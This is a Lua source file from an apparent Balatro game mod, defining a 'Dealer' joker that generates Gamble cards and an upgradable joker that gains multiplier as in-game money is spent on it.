VSM.misc_joker{name = 'Dealer',
    rarity = 'mythic',
    desc = {
        '{C:purple}+3 consumable slots',
        'sell this joker to gain {C:vsm_gamble_prob}+0.1 gamble probability',
        'for each {C:vsm_gamble}Gamble Card{} in your {C:attention}consumable slots',
        'creates {C:attention}random {C:vsm_gamble}Gamble Card{} at end of {C:attention}round',
        '{C:inactive}(must have room)',
    },
    add_to_deck = function(self, card, from_debuff)
        G.consumeables:change_size(3)
    end,
    calculate = function(self, card, context)
        if context.end_of_round and not context.individual and not context.repetition then
            local gcard = create_card('Gamble', G.consumeables, nil, nil, nil, nil, nil, 'vsm_' .. self.key)
            gcard:add_to_deck()
            G.consumeables:emplace(gcard)
            card:juice_up(0.3, 0.5)
            return {
                message = '+1 Gamble',
                colour = G.C.VSM.GAMBLE
            }
        end
        if context.selling_self then
            local gamble_count = 0
            for i = 1, #G.consumeables.cards do
                if G.consumeables.cards[i].ability.set == 'Gamble' then
                    gamble_count = gamble_count + 1
                end
            end
            gamble_count = gamble_count * 0.1
            G.GAME.vsm_gamble.probability = G.GAME.vsm_gamble.probability + gamble_count
            return {
                message = '+' .. gamble_count,
                colour = G.C.VSM.GAMBLE_PROB
            }
        end
    end,
    remove_from_deck = function(self, card, from_debuff)
        G.consumeables:change_size(-3)
    end
}
VSM.misc_joker{key = 'upgrade_1',
    rarity = 3,
    name = '#1#J1 | Big num - Big good',
    desc = {
        '{V:1}$#2#',
        'Gains {X:mult,C:white}X#4#{} Mult for',
        'each {C:attention}level{} bought',
        '{X:mult,C:white}X#3#{}                  {C:inactive}(#5#/5)',
    },
    config = { mult = { gain = 0.5, current = 1 }, cost = { gain = 5, current = 5 }, level = 0, used = false },
    loc_vars = function(self, info_queue, card)
        local cm = card.ability.mult
        local cc = card.ability.cost
        local cl = card.ability.level
        local money_color
        if cl < 5 then
            money_color = G.C.MONEY
        else
            money_color = G.C.VSM.BLACK
        end
        return { vars = { '#', cc.current, cm.current, cm.gain,
        cl, colours = { money_color } } }
    end,
    can_use = function(self, card)
        return G.GAME.dollars >= card.ability.cost.current and card.ability.level < 5
    end,
    use = function(self, card)
        ease_dollars(math.negate(card.ability.cost.current))
        card.ability.level = card.ability.level + 1
        card.ability.mult.current = card.ability.mult.current + card.ability.mult.gain
        if card.ability.level < 5 then
            card.ability.cost.current = card.ability.cost.current + card.ability.cost.gain
        end
    end,
    calculate = function(self, card, context)
        if context.joker_main then
            return {
                xmult = card.ability.mult.current
            }
        end
    end
}